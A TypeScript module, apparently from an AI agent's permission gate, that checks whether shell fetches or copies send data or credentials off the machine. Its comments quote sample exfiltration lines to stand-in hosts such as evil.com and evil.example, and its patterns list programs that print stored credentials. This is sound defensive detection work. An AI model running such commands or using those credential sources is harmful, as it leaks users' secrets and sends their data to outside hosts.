// ── What a fetch carries off this machine (1.48) ─────────────────────────────────────────────────────────────
//
// 1.42 read "a fetch carries a secret" as *a fetch, and any substitution anywhere on the line*. Measured over
// 1,242 real fetch commands that carded 649 of them (§25.84): `$(seq 1 5)` paginating an API, `${VERSION}` in a
// download URL, a JSON-RPC call to a local node. A card that fires on those teaches the person to answer without
// reading, and the three installers 1.44 made ask get waved through with them. The reading now asks what the
// shell will actually hand a fetch that leaves — and keeps asking whenever the line cannot say.
import { closingQuote, firstFrom } from '../core/ahead.js';
import type { PermissionRequest } from '../workers/adapter.js';
import { credentialName, secretNamed } from './floors.js';
import { SHELL_LINE } from '../core/budgets.js';
import { bodiesRun, bodiless, ENV_ASSIGN, FETCHES, foreignShellLines, gitVerbAt, headOf, inlineProgramOf, isTool, oneSpaced, stagesOf, UNREAD_PROGRAM, unwrapped, withoutBodies, wordsOf } from './shell-line.js';
import { scan, spliced } from './shell-scan.js';
import { wordText } from './shell-word.js';

/** Tools that copy, and reach only when an end of the copy is remote: `rsync -a build/ /tmp/out/` is a local copy. */
const COPIES = /(?:^|[\s;&|(`/])(?:scp|rsync)(?=$|[\s;&|)`])/iu;
/** A remote end, as `scp` and `rsync` read one: a colon with no slash before it — `host:path`, `user@host:path`,
 *  `rsync://…`. `./a:b` is local, exactly as rsync itself reads it. */
const REMOTE_END = /^[^/:]+:/u;

/** A credential a fetch hands over by flag or header, spelled out or not: a literal bearer token leaves as surely as
 *  `$API_TOKEN` does. */
const CREDENTIAL_FLAG = /(?:^|\s)(?:-u|--user|--proxy-user|--oauth2-bearer|--cookie|--password|--http-password)(?:[\s=]|$)|\b(?:proxy-)?authorization ?:|\b(?:cookie|x-api-key|api-key|x-auth-token) ?:/iu;
/** This machine, by name. A fetch whose every target is one of these leaves nothing: it is a local dev server or
 *  a local node, and "outward" means off the machine (1.48). */
const LOOPBACK = /^(?:localhost|[\w-]+\.localhost|127(?:\.\d{1,3}){3}|0\.0\.0\.0|\[::1\])$/iu;
/** A URL written with a scheme, read from where its scheme starts: its host. */
const URL_HOST = /\b[a-z][\w+.-]*:\/\/(?:[^\s/'"?#@]*@)?(\[[^\]\s]+\]|[^\s/'"?#:]+)/iuy;
const SCHEME_CHAR = /[\w+.-]/iu;
const SCHEME_START = /\b[a-z]/iuy;
/** A host written without a scheme, as curl takes one: a dotted name ending in a label that starts with a letter,
 *  or an IPv4 address, then a path, a query or a fragment — `evil.example/?d=…`, `10.0.0.5:8080/x`. A file name
 *  (`out.json`), a line reference (`modes.ts:331`) and a version (`0.0.1012:`) are none of those. */
const BARE_HOST = /(?:^|[\s'"=])((?:[\w-]+\.)+[a-z][\w-]*|\d{1,3}(?:\.\d{1,3}){3})(?::\d+)?[/?#]/giu;
/** `curl -s localhost:3000/health`: curl's own schemeless spelling of this machine. */
const BARE_LOOPBACK = /(?:^|[\s'"=])(?:localhost|127(?:\.\d{1,3}){3}|0\.0\.0\.0)(?::\d+)?(?=[\s/'"]|$)/iu;

/** The secret reading, asked of a bare command. `secretNamed` reads a call's named fields and falls back to its
 *  sentence; a request whose sentence *is* the command asks the same question with less in hand, which is what
 *  `shellGrantTarget` has — it is given a command, never a call. One reading of what a secret is, asked from a
 *  third place (R7): `core/secrets.ts` for the paths, `floors.ts` for the names, and neither copied here. */
const asCall = (command: string): PermissionRequest => ({ tool: 'Bash', input: { command }, what: command, blastRadius: '', reversible: true });

/** Where the scheme before a `://` at `at` starts: the first letter at a word's start in the run of scheme characters
 *  before it, none before `from` — or -1. */
const schemeBefore = (text: string, from: number, at: number): number => {
  let start = at;
  while (start > from && SCHEME_CHAR.test(text[start - 1] ?? '')) start -= 1;
  for (let p = start; p < at; p += 1) {
    SCHEME_START.lastIndex = p;
    if (SCHEME_START.test(text)) return p;
  }
  return -1;
};

/** The host of each URL written with a scheme, in order — its scheme read back from its `://`, once (row 41): as one
 *  regex, every letter of a run like `a-b-c…` began a scheme read on to the run's end, and a fetch with a long one
 *  held the loop for the square of it. */
const urlHosts = (text: string): readonly string[] => {
  const hosts: string[] = [];
  let from = 0;
  for (let at = text.indexOf('://'); at >= 0; at = text.indexOf('://', Math.max(at + 1, from))) {
    const start = schemeBefore(text, from, at);
    URL_HOST.lastIndex = Math.max(start, 0);
    const m = start < 0 ? null : URL_HOST.exec(text);
    if (m === null) continue;
    hosts.push(m[1] ?? '');
    from = URL_HOST.lastIndex;
  }
  return hosts;
};

/** A fetch whose target is off this machine — or which names no target the line can read, which is the side to be
 *  wrong on: `curl "$BASE/x"` could be anywhere. **Every** target counts, written with a scheme or without: a bare
 *  `localhost:1` beside `evil.example/?d=…` made the whole fetch read as staying home (R20 pass 7). */
const leavesThisMachine = (fetch: string): boolean => {
  const hosts = [...urlHosts(fetch), ...[...fetch.matchAll(BARE_HOST)].map((m) => m[1] ?? '')];
  return hosts.length === 0 ? !BARE_LOOPBACK.test(fetch) : hosts.some((host) => !LOOPBACK.test(host));
};

/** Every fetch in the command that leaves this machine. */
export const fetchesOff = (one: string): readonly string[] => stagesOf(one).filter((stage) => FETCHES.test(stage) && leavesThisMachine(stage));

/** An end the line cannot read by itself: an expansion before its first `/`, which is where a `host:` would come
 *  from. `"$DEPLOY_TARGET"` and `$REMOTE` are unknown; `$HOME/x`, `$OUT_DIR/x` and `$(pwd)/x` name a directory here. */
const UNREAD_END = /^[^/]*(?:\$|`)/u;
const HERE_DIRECTORY = /^(?:\$\{?(?:HOME|PWD|OLDPWD|TMPDIR|[A-Z_]*_(?:DIR|PATH))\}?|\$\(pwd\))\//u;
const LEADING_VARIABLE = /^\$\{?([A-Za-z_]\w*)/u;
// The closing run is matched from its first quote only: tried from each, a word of 20k quotes cost the square of it (row 41).
const unquoted = (word: string): string => word.replace(/^["']+/u, '').replace(/(?<!["'])["']+$/u, '');

/** Whether a copy's end leaves this machine: a `host:` end, or one the line cannot read — unless the line binds the
 *  variable it starts with to an end that stays (`S=/tmp/x; rsync -a src/ "$S"/`). */
const endLeaves = (end: string, bound: Bindings, seen: Set<string>): boolean => {
  if (REMOTE_END.test(end)) return true;
  if (!UNREAD_END.test(end) || HERE_DIRECTORY.test(end)) return false;
  const name = LEADING_VARIABLE.exec(end)?.[1] ?? '';
  const values = seen.has(name) ? undefined : bound.get(name);
  seen.add(name);
  return values === undefined || values.some((value) => endLeaves(unquoted(value), bound, seen));
};

/** A `scp` or `rsync` with a remote end — **or an end it cannot read**. 1.48 read an end it could not read as
 *  local, nine lines below a fetch that reads a target it cannot read as leaving: two readings of one unknown,
 *  disagreeing, and `rsync -az dist/ "$DEPLOY_TARGET"` went quiet (R20 pass 7). An unknown is not local. */
export const copiesOff = (one: string): boolean => {
  const bound = bindingsOf(one);
  return stagesOf(one).some((stage) => COPIES.test(stage) && wordsOf(stage).slice(1).some((word) => !word.startsWith('-') && endLeaves(unquoted(word), bound, new Set())));
};

/** A name bound on the line itself — `X=…` or `for X in …` — up to where its value starts. */
const BOUND = /(?:^|[\s;&|(])(?:for ([A-Za-z_]\w*) in |([A-Za-z_]\w*)=)/gu;
const WORD = /\S*/uy;
type Bindings = ReadonlyMap<string, readonly string[]>;

/** Where each value bound on the line ends — a `for` list at its `;`; a `"…"`, `'…'` or `$(…)` at its close, or else
 *  the word it starts; any other value its word — read once from the left (row 41): as one regex, a `$(` or a `"`
 *  that never closed was read on to the line's end from each, and `a=$(` repeated cost the square of the line. */
const valuesOf = (text: string): { readonly list: (at: number) => number; readonly value: (at: number) => number } => {
  const [semicolon, paren, single, double] = [firstFrom(text, ';'), firstFrom(text, ')'), firstFrom(text, "'"), closingQuote(text, '"', { cross: true })];
  const word = (at: number): number => {
    WORD.lastIndex = at;
    WORD.test(text);
    return WORD.lastIndex;
  };
  const past = (shut: number, at: number): number => (shut < 0 ? word(at) : shut + 1);
  return {
    list: (at) => (semicolon(at) < 0 ? text.length : semicolon(at)),
    value: (at) => {
      if (text[at] === '"') return past(double(at), at);
      if (text[at] === "'") return past(single(at + 1), at);
      return text.startsWith('$(', at) ? past(paren(at + OPENS.length), at) : word(at);
    },
  };
};

/** Every name the line binds, with every value it binds it to. */
const bindingsOf = (text: string): Bindings => {
  const bound = new Map<string, string[]>();
  const ends = valuesOf(text);
  const head = new RegExp(BOUND);
  for (let m = head.exec(text); m !== null; m = head.exec(text)) {
    const end = m[1] === undefined ? ends.value(head.lastIndex) : ends.list(head.lastIndex);
    const name = m[1] ?? m[2] ?? '';
    const values = bound.get(name) ?? [];
    values.push(text.slice(head.lastIndex, end));
    bound.set(name, values);
    head.lastIndex = end;
  }
  return bound;
};

/** A single-quoted span holds `$` as a character: each is emptied, and a double-quoted one stepped over whole, as
 *  `'[^']*'|"(?:[^"\\]|\\.)*"` reads them — once from the left (row 41): as that regex, a `"` that never closed was read
 *  on to the line's end from each. */
const singleQuotesEmptied = (text: string): string => {
  const [single, double] = [firstFrom(text, "'"), closingQuote(text, '"', { cross: true })];
  let [out, from] = ['', 0];
  const quote = /['"]/gu;
  for (let m = quote.exec(text); m !== null; m = quote.exec(text)) {
    const shut = m[0] === "'" ? single(m.index + 1) : double(m.index);
    if (shut < 0) continue;
    if (m[0] === "'") [out, from] = [`${out}${text.slice(from, m.index)}''`, shut + 1];
    quote.lastIndex = shut + 1;
  }
  return out + text.slice(from);
};
/** The command as the shell will expand it, quoted spans still in place: a literal heredoc body is text. */
const expandable = (command: string): string => oneSpaced(withoutBodies(command, 'literal'));
/** The text the shell will expand: a single-quoted span and a literal heredoc body hold `$` as a character. */
const expanding = (command: string): string => singleQuotesEmptied(expandable(command));

const OPENS = '$(';
const ARITHMETIC = '$((';

/** Every outermost command substitution's text, backticks included, in **one pass** with a stack of open
 *  parentheses: a `$(` closes where its own parenthesis does, and one never closed runs to the end. Only the
 *  outermost are kept, and nothing is lost by it — an outer one holds every inner one's text, and holds its `$`
 *  too, so it is never provably quiet when an inner one is not. The reading before scanned forward from every
 *  `$(`, and a line of them took seconds (R20 pass 7). `$((…))` is arithmetic and prints a number. */
const substitutionSpans = (text: string): readonly Span[] => {
  const found: Span[] = [...text.matchAll(/`([^`]*)`/gu)].map((m) => [m.index + 1, m.index + 1 + (m[1] ?? '').length]);
  const open: number[] = [];
  let outer = -1;
  for (let i = 0; i < text.length; i += 1) {
    if (text[i] === ')' && open.pop() === outer && outer >= 0) {
      found.push([outer, i]);
      outer = -1;
    } else if (text.startsWith(OPENS, i) && !text.startsWith(ARITHMETIC, i)) {
      i += 1;
      open.push(outer < 0 ? (outer = i + 1) : -1);
    } else if (text[i] === '(') open.push(-1);
  }
  if (outer >= 0) found.push([outer, text.length]);
  return found.sort((a, b) => a[0] - b[0]);
};
/** A substitution's inside, as `[from, to)` of the text it was found in. */
type Span = readonly [number, number];
const substitutionsIn = (text: string): readonly string[] => substitutionSpans(text).map(([from, to]) => text.slice(from, to));

/** Programs whose output is never a stored secret: counts, names, dates, hashes, process and repository facts.
 *  **Closed on purpose** — what prints a secret is open-ended (`security`, `gh auth token`, `cat` of any file), so
 *  anything not here is read as a secret source, and the list can only be argued *into*. */
const PRINTS_NO_SECRET: ReadonlySet<string> = new Set([
  'seq', 'jot', 'date', 'wc', 'basename', 'dirname', 'pwd', 'uname', 'whoami', 'id', 'hostname', 'nproc', 'expr',
  'shasum', 'sha1sum', 'sha256sum', 'md5', 'md5sum', 'cksum', 'stat', 'ls', 'find', 'pgrep', 'lsof', 'echo',
  'printf', 'true', 'false', 'mktemp', 'which',
]);
/** Filters that print only what they are fed — quiet while they are handed no file of their own. */
const FILTERS: ReadonlySet<string> = new Set(['tr', 'cut', 'sort', 'uniq', 'head', 'tail']);
const GIT_FACTS: ReadonlySet<string> = new Set(['rev-parse', 'describe', 'rev-list', 'symbolic-ref', 'branch', 'log', 'status']);
const LITERAL = /^(''|"")$/u;
/** What turns a quiet program into one that prints contents (R20 pass 7): `find -exec cat {} +` runs anything, and
 *  `git log -p` prints every line ever committed. `ps` is off the list altogether — a process's arguments are where
 *  a token passed on a command line sits. */
const RUNS_OR_PRINTS_CONTENT: Readonly<Record<string, RegExp>> = {
  find: /\s-(?:exec|execdir|ok|okdir|fprint|fls)\b/u,
  git: /\s(?:-p|-u|--patch\S*|-L\S*|--full-diff|--word-diff\S*|--cc|-c|-m|--format\S*|--pretty\S*)(?=\s|$)/u,
};

const printsNoSecretStage = (stage: string): boolean => {
  const words = unwrapped(wordsOf(stage));
  const head = headOf(words);
  // git's own options before its verb say which repository, not what is printed: read the verb and after (1.47).
  const from = head === 'git' ? gitVerbAt(words) : 0;
  if (RUNS_OR_PRINTS_CONTENT[head]?.test(` ${words.slice(from).join(' ')}`) === true) return false;
  if (head === 'git') return GIT_FACTS.has(words[from] ?? '');
  if (FILTERS.has(head)) return words.slice(1).every((w) => w.startsWith('-') || LITERAL.test(w));
  return head === '' || PRINTS_NO_SECRET.has(head);
};

/** A substitution the line proves prints no secret: no variable inside it, no secret named in it, and every
 *  program in it one that prints none. Anything else — `$(security find-generic-password -w)`, `$(cat token)`,
 *  `$(curl …)` — may, and is read as if it does. */
const printsNoSecret = (inner: string): boolean => !/[$`]/u.test(inner) && secretNamed(asCall(inner)) === null && oneSpaced(inner).split(/[;&|]+/u).every(printsNoSecretStage);

const VARIABLE = /\$\{?([A-Za-z_]\w*)/gu;

/** What a variable's name can say it holds when that is not a secret: where a request goes, which thing it is
 *  about, how many, when. **Closed, and argued into only**, read on the name's last word upper-cased — `REPO`,
 *  `API_BASE_URL`, `PROJECT_REF`, `NODE_VERSION`. 1.48 read the other way, from a list of what a credential is
 *  called, and the real names walked past it: `$GH_PAT`, `$STRIPE_SK`, `$MNEMONIC`, `$SLACK_WEBHOOK_URL`, and in
 *  this machine's own history `$PW`, `$TOK` and `$ANON` (R20 pass 7). A name that cannot say is read as a secret.
 *  `BIN`, `CMD`, `CURL`, `WGET` say a program: `$CURL_BIN https://x/file` is a download, not a payload (R20 re-review
 *  of sends-body). */
const SAYS_NO_SECRET = /(?:^|_)(?:URL|URI|HOST|HOSTNAME|PORT|ADDR|ADDRESS|IP|DOMAIN|ORIGIN|BASE|ENDPOINT|PATH|DIR|FILE|NAME|ID|REF|SHA|REV|TAG|BRANCH|VERSION|VER|OWNER|REPO|ORG|USER|SLUG|PAGE|OFFSET|LIMIT|COUNT|INDEX|DATE|TIME|TS|YEAR|MONTH|DAY|UA|LANG|LOCALE|REGION|ENV|MODE|TYPE|KIND|FORMAT|ARCH|OS|PLATFORM|TARGET|CHAIN|NETWORK|QUERY|TOPIC|ROUND|WINDOW|ROW|COL|STATUS|HOME|PWD|RANDOM|BIN|CMD|CURL|WGET)$/u;

/** **What a fetch that leaves carries, read through the line**: every variable in it, and — where the line binds one
 *  — the variables and substitutions its value is made of, so `URL="https://x/?t=$GH_PAT"; curl "$URL"` carries
 *  `GH_PAT` under a name that says `URL`. A variable bound on the line is as quiet as what it is bound to; one the
 *  line does not bind is as quiet as its name can say. */
const carriesAnUnknown = (leaving: readonly string[], live: string): boolean => {
  const bound = bindingsOf(live);
  const seen = new Set<string>();
  const unknown = (text: string): boolean =>
    substitutionsIn(text).some((inner) => !printsNoSecret(inner)) ||
    [...text.matchAll(VARIABLE)].some(([, name = '']) => {
      if (seen.has(name)) return false;
      seen.add(name);
      const values = bound.get(name);
      return values === undefined ? credentialName(name) || !SAYS_NO_SECRET.test(name.toUpperCase()) : values.some(unknown);
    });
  return leaving.some(unknown);
};

/** Programs whose whole job is to print a stored credential. Not a list of every way to print one — that is what
 *  `PRINTS_NO_SECRET` is closed against — only the ones a line can be caught naming on its way to *this* machine. */
const CREDENTIAL_SOURCE = /\b(?:security find-|gh auth token|op (?:read|item get)|vault (?:kv get|read)|printenv|aws configure get|gcloud auth print-|git credential)/u;

/** A credential the line itself names: a guarded path or a secret-shaped name anywhere on it (1.42's reading,
 *  unchanged), one handed over by flag or header, a variable named for one, or a program that prints one. */
const namesACredential = (command: string, fetches: readonly string[], live: string): boolean =>
  secretNamed(asCall(command)) !== null ||
  fetches.some((fetch) => CREDENTIAL_FLAG.test(fetch)) ||
  [...live.matchAll(VARIABLE)].some((m) => credentialName(m[1] ?? '')) ||
  substitutionsIn(live).some((inner) => CREDENTIAL_SOURCE.test(inner));

/** **A fetch carries a secret** when the line names a credential and hands it to *any* fetch — this machine
 *  included, because a local port can be a tunnel or a proxy and nothing on the line says it is not — or when a
 *  fetch that leaves this machine runs beside a substitution the line cannot prove prints no secret. So what
 *  loopback forgives is only the unknown: `$(curl -s localhost:8545 …)` beside a local node is a developer's
 *  loop, and `HEDERA_PRIVATE_KEY` sent to that node still asks. `${OWNER}`, `$((page+1))` and `$(date +%s)`
 *  carry nothing anywhere. */
export const carriesSecret = (command: string, one: string, leaving: readonly string[]): boolean => {
  const fetches = stagesOf(one).filter((stage) => FETCHES.test(stage));
  if (fetches.length === 0) return false;
  const live = expanding(command);
  if (namesACredential(command, fetches, live) || (leaving.length > 0 && substitutionsIn(live).some((inner) => !printsNoSecret(inner)))) return true;
  return carriesAnUnknown(fetchesOff(expandable(command)).map(singleQuotesEmptied), live);
};

// ── A fetch that sends (sends-body) ──────────────────────────────────────────────────────────────────────────
//
// `-X POST|PUT|DELETE` was the only send the reading knew, and curl's own is wider: `-d`, `-F`, `-T` and `--json`
// each make a POST or a PUT with no `-X` written, `-G` alone moves the data back into the URL, any verb but a read's
// sends (`READ_METHOD`), and wget spells the same ways of its own. So `curl -d amount=999 https://evil.com/charge` was allow on full-auto, past the money
// floor, the secret floor and the judge alike. Read **per program** — wget's `-d` is debug and its `-T` a timeout —
// and **on the words the shell will hand it**: quoted text, a heredoc body and a substitution are each one value,
// never an option (`-H "X-Note: use -d"` carries no `-d`; `date -d` inside `$(…)` is date's), and each substitution,
// each program handed to a shell and each body a shell runs is a line of its own. A word that expands — `$FLAGS`,
// `$(printf -- -d)` — is a value too: what it expands to is not on the line, the boundary 1.48 drew for what a fetch
// carries.

/** curl's short options that take a value: the letter ends its bundle, and the rest of the word — else the next word
 *  — is the value. **Case-sensitive**, as curl reads them: `-D` dumps headers, `-d` sends data; `-T` uploads, `-t`
 *  is a telnet option. Every other letter is a switch, and an unknown one is read as a switch too. */
const CURL_TAKES_A_VALUE = /[AbcCdDeEFHKmoPQrtTuUwxXyYz]/u;
/** **Two classes of body, because `-G` tells them apart** (R20 review, curl 8.7.1 driven against a loopback listener):
 *  `-G` moves the *data* — `-d`, `--data*`, `--json` — into the URL and the request is a GET; a *form* is still a
 *  multipart POST beside it, an *upload* still a PUT, and `-K`, a config file the line cannot read, may hold either.
 *  Long names whole, with curl 8.3's `--expand-` prefix, glued to `=` or not: `--form-escape` is a switch, and
 *  `--dump-header` and `--doh-url` only start like `--data`. */
const CURL_DATA = /^--(?:expand-)?(?:data(?:-ascii|-binary|-raw|-urlencode)?|json)$/u;
const CURL_UPLOAD = /^--(?:expand-)?(?:form(?:-string)?|upload-file|config)$/u;
const CURL_DATA_LETTER = '-d';
const CURL_UPLOAD_LETTERS: ReadonlySet<string> = new Set(['-F', '-T', '-K']);
const CURL_REQUEST = /^--(?:expand-)?request$/u;
/** `-G`/`--get`, which moves the data and only the data: a method named beside it still sends, and so does a form. */
const CURL_GET = /^(?:-[^-]*G|--get$)/u;
/** **A method named outright sends unless it is one of these** — the verbs that only read, closed and argued into.
 *  The other way round was a list of verbs that send, and every verb it did not name (`MKCOL`, `COPY`, `PURGE`, a
 *  misspelling, a `$METHOD` the line cannot read) went quiet; this way a verb nobody listed costs a card, and a read
 *  never does. Case-insensitive, as a server reads them. */
const READ_METHOD = /^(?:GET|HEAD|OPTIONS|TRACE|PROPFIND|SEARCH|QUERY|REPORT)$/iu;
/** A `-X`/`--request`/`--method` value that sends: named, and not a read. */
const sendingMethod = (value: string): boolean => value !== '' && !READ_METHOD.test(value);
/** curl's long switches as a line writes them before a `-G`. **A `-G` after any other unglued long option may be that
 *  option's value** (`--referer -G`) and is read as one, so that a POST is never read as a GET by a value that looks
 *  like a switch. Closed, and argued into: a switch missing here costs a card on `--that -G`, never a silence. */
const CURL_SWITCHES: ReadonlySet<string> = new Set([
  '--silent', '--show-error', '--fail', '--fail-with-body', '--fail-early', '--location', '--location-trusted', '--insecure', '--compressed',
  '--include', '--head', '--verbose', '--globoff', '--no-buffer', '--no-progress-meter', '--remote-name', '--create-dirs', '--path-as-is',
  '--http1.1', '--http2', '--http2-prior-knowledge', '--http3', '--ipv4', '--ipv6', '--next', '--retry-all-errors', '--ssl-reqd', '--tlsv1.2', '--tlsv1.3',
  '--basic', '--digest', '--anyauth', '--ntlm', '--negotiate',
]);
/** An option as curl reads it from a word: a long one, a bundle's switch letters, or one letter with its value. */
type Named = { readonly name: string; readonly value: string };
/** …whether its value is the next word, rather than glued to its own, */
type Option = Named & { readonly next: boolean };
/** …and whether the word surely stands as an option, rather than as the value of the long option before it, and which
 *  word its value is, when it is a word of its own (else -1). */
type CurlOption = Named & { readonly sure: boolean; readonly at: number };
/** What one word says: its options, how many words after it it took as a value, and whether the word after those
 *  surely stands as an option. */
type Read = { readonly options: readonly Option[]; readonly took: number; readonly sure: boolean };
const NO_OPTION: Read = { options: [], took: 0, sure: true };
/** How a fetch reads its words: the short letters that take a value, the long names known to take the next word, and
 *  the long switches known to take none. */
type Grammar = { readonly letters: RegExp; readonly takes: (name: string) => boolean; readonly switches: ReadonlySet<string> };
const CURL: Grammar = { letters: CURL_TAKES_A_VALUE, takes: (name) => CURL_DATA.test(name) || CURL_UPLOAD.test(name) || CURL_REQUEST.test(name), switches: CURL_SWITCHES };

/** A long option with its value glued — else its next word, taken as its value only where the name is known to take
 *  one (a body's, `--request`'s). Any other long option is left with its next word in place — a table of which take
 *  one runs to hundreds per version and would fail toward silence — so a body flag standing there is still read, and
 *  a `-G` standing there is not (`CURL_SWITCHES`). */
const longOption = (grammar: Grammar, word: string, next: string): Read => {
  const at = word.indexOf('=');
  const name = at < 0 ? word : word.slice(0, at);
  const takes = at < 0 && grammar.takes(name);
  return { options: [{ name, value: at < 0 ? next : word.slice(at + 1), next: at < 0 }], took: takes ? 1 : 0, sure: at >= 0 || takes || grammar.switches.has(name) };
};

/** A bundle's options: its switch letters, then the first letter that takes a value, with the rest of the word — else
 *  the next word. `-sSd a=1` is silent, show-error, data; `-od` is `-o d`. */
const shortOptions = (grammar: Grammar, letters: string, next: string): Read => {
  const at = letters.search(grammar.letters);
  const switches = { name: `-${at < 0 ? letters : letters.slice(0, at)}`, value: '', next: false };
  if (at < 0) return { options: [switches], took: 0, sure: true };
  const rest = letters.slice(at + 1);
  return { options: [switches, { name: `-${letters[at] ?? ''}`, value: rest === '' ? next : rest, next: rest === '' }], took: rest === '' ? 1 : 0, sure: true };
};

const wordOptions = (grammar: Grammar, word: string, next: string): Read =>
  word.startsWith('--') ? longOption(grammar, word, next) : word.startsWith('-') && word.length > 1 ? shortOptions(grammar, word.slice(1), next) : NO_OPTION;

/** The words after the program as the options it reads them as, left to right as it does; `--` ends the options. */
const optionsOf = (grammar: Grammar, words: readonly string[]): readonly CurlOption[] => {
  const options: CurlOption[] = [];
  let sure = true;
  for (let i = 0; i < words.length && words[i] !== '--'; i += 1) {
    const read = wordOptions(grammar, words[i] ?? '', words[i + 1] ?? '');
    options.push(...read.options.map(({ name, value, next }) => ({ name, value, sure, at: next ? i + 1 : -1 })));
    [sure, i] = [read.sure, i + read.took];
  }
  return options;
};

/** A curl that sends: a method that does, a form or an upload, or data that no `-G` moves into the URL. */
const curlSends = (words: readonly string[]): boolean => {
  const options = optionsOf(CURL, words);
  const method = options.some(({ name, value }) => (name === '-X' || CURL_REQUEST.test(name)) && sendingMethod(value));
  const upload = options.some(({ name }) => CURL_UPLOAD.test(name) || CURL_UPLOAD_LETTERS.has(name));
  const data = options.some(({ name }) => CURL_DATA.test(name) || name === CURL_DATA_LETTER);
  return method || upload || (data && !options.some(({ name, sure }) => sure && CURL_GET.test(name)));
};
const TWO = 2;

/** wget's long options that send — wget2 takes the same — a body under any of its four names, and a method that does,
 *  each as any unambiguous prefix, which is how getopt reads a long option (`--post-d` is `--post-data`). Its short
 *  flags are never a body: `-d` is debug, `-T` a timeout, `-F` force-html. */
const WGET_BODY: readonly string[] = ['post-data', 'post-file', 'body-data', 'body-file'];
const WGET_METHOD = 'method';
/** `--post-d`, `--body-f`, `--meth`: the shortest prefix that names one option and no other. */
const WGET_LEAST = { body: 6, method: 4 } as const;
const abbreviates = (name: string, full: string, least: number): boolean => name.length >= least && full.startsWith(name);
const wgetSends = (words: readonly string[]): boolean =>
  words.some((word, i) => {
    if (!word.startsWith('--')) return false;
    const at = word.indexOf('=');
    const name = word.slice(TWO, at < 0 ? undefined : at);
    if (WGET_BODY.some((full) => abbreviates(name, full, WGET_LEAST.body))) return true;
    return abbreviates(name, WGET_METHOD, WGET_LEAST.method) && sendingMethod(at < 0 ? words[i + 1] ?? '' : word.slice(at + 1));
  });

/** wget's short options that take a value — `-n` too, whose value is `v`, `c`, `d`, `H` or `p` — every other letter a
 *  switch; and its long switches as a line writes them before an option, closed as `CURL_SWITCHES` is. */
const WGET: Grammar = {
  letters: /[aABDeiIlnoOPQRtTUwX]/u,
  takes: () => false,
  switches: new Set([
    '--quiet', '--verbose', '--no-verbose', '--continue', '--timestamping', '--no-clobber', '--no-check-certificate', '--server-response',
    '--show-progress', '--content-disposition', '--recursive', '--no-parent', '--mirror', '--spider', '--force-directories', '--no-directories',
    '--no-host-directories', '--page-requisites', '--convert-links', '--adjust-extension', '--inet4-only', '--inet6-only',
  ]),
};
/** The options naming a file on this machine that the fetch writes — the response, its headers, cookies, a trace or
 *  a log, the directory it saves in. **Per program**: `-O` is wget's file and curl's remote name, `-c` is curl's
 *  cookie jar and wget's continue. */
const WRITES: Readonly<Record<'curl' | 'wget', readonly [Grammar, ReadonlySet<string>]>> = {
  curl: [CURL, new Set(['-o', '--output', '--output-dir', '-D', '--dump-header', '-c', '--cookie-jar', '--trace', '--trace-ascii', '--stderr'])],
  wget: [WGET, new Set(['-O', '--output-document', '-o', '--output-file', '-a', '--append-output', '-P', '--directory-prefix'])],
};
/** **The words a fetch only writes to** (review of task #391's fix): of the words after `curl` or `wget`, the index of
 *  each that is the value of an option naming a file this machine keeps, and so never a URL. Only a value standing in
 *  a word of its own, after a word that surely is that option: after `-d` or an unknown long option, `-o` may be a
 *  value, and the word after it a URL. */
export const writtenAt = (program: 'curl' | 'wget', words: readonly string[]): ReadonlySet<number> => {
  const [grammar, writes] = WRITES[program];
  return new Set(optionsOf(grammar, words).filter(({ name, sure, at }) => sure && at >= 0 && writes.has(name)).map(({ at }) => at));
};

const BLANK = '_';
/** The words of a stage as its program is handed them: cut where the scan's blanked line has a blank, so the inside
 *  of a quote, a heredoc body and a substitution each stay one word — one value — and read as the shell hands them,
 *  quotes taken (`-d"a=1"` is `-da=1`, `-X "POST"` is `-X POST`). */
const optionWords = (stage: string): readonly string[] => {
  const text = bodiless(stage);
  const code = scan(text).code;
  const blanked = spliced(code, substitutionSpans(code), (from, to) => BLANK.repeat(to - from));
  return [...blanked.matchAll(/\S+/gu)].map((m) => wordText(text, m.index, m.index + m[0].length));
};

/** A fetch stage that sends, read by the program it runs from the word that names it: `sudo curl`, `xargs -I{} curl`,
 *  `/usr/bin/curl`, `X=1 curl` and `'curl'` each hand curl the words after it. **A program word the line cannot
 *  read** — `$(which curl)`, `` `which curl` ``, `$CURL_BIN` — on a stage that names a fetch is read as the fetch it
 *  names, through both grammars, since which of the two it is the line cannot say either (R20 review: each of those
 *  was outward on dev and went quiet on the first cut). A program the line can read is read as itself: `grep -d skip
 *  'curl' .` hands grep a word. */
const sendsInStage = (stage: string): boolean => {
  const words = optionWords(stage);
  const program = unwrapped(words.filter((word) => !ENV_ASSIGN.test(word)));
  const unread = UNREAD_PROGRAM.test(program[0] ?? '') ? program.slice(1) : [];
  const after = (tool: string): readonly string[] => {
    const at = words.findIndex((word) => isTool(word, tool));
    return at < 0 ? unread : words.slice(at + 1);
  };
  const wget = after('wget');
  return curlSends(after('curl')) || wgetSends(wget.length > 0 ? wget : after('wget2'));
};

/** The lines a line runs as lines of their own: what its substitutions run — not in a literal body or single quotes,
 *  where `$(…)` is text — the programs it hands a shell, the bodies a shell runs, and the shell lines another
 *  language's program runs (`os.system("curl …")`, `execSync('curl …')` — R20 review; the reading `runsFetched` has). */
const linesRun = (one: string): readonly string[] => {
  const stages = stagesOf(one);
  return [...substitutionsIn(expanding(one)), ...stages.flatMap((stage) => inlineProgramOf(stage) ?? []), ...bodiesRun(one), ...foreignShellLines(one, stages)];
};

/** **A fetch off this machine that sends** — by a method that sends or by a body — on the line or on any line it runs,
 *  however deep, once per level; past the depth it reads to, the worst it could be. Only a fetch that leaves is asked
 *  (`curl -d x localhost:3000` is a developer's loop), and every one that leaves is. A line that names no fetch is
 *  not read at all — nor is a line inside it — which is what keeps a crafted run of sixty thousand `$(` a pass. */
export const sendsOff = (one: string, nested = 0): boolean =>
  FETCHES.test(one) && (nested > SHELL_LINE.nesting || fetchesOff(one).some(sendsInStage) || linesRun(one).some((line) => sendsOff(oneSpaced(line), nested + 1)));
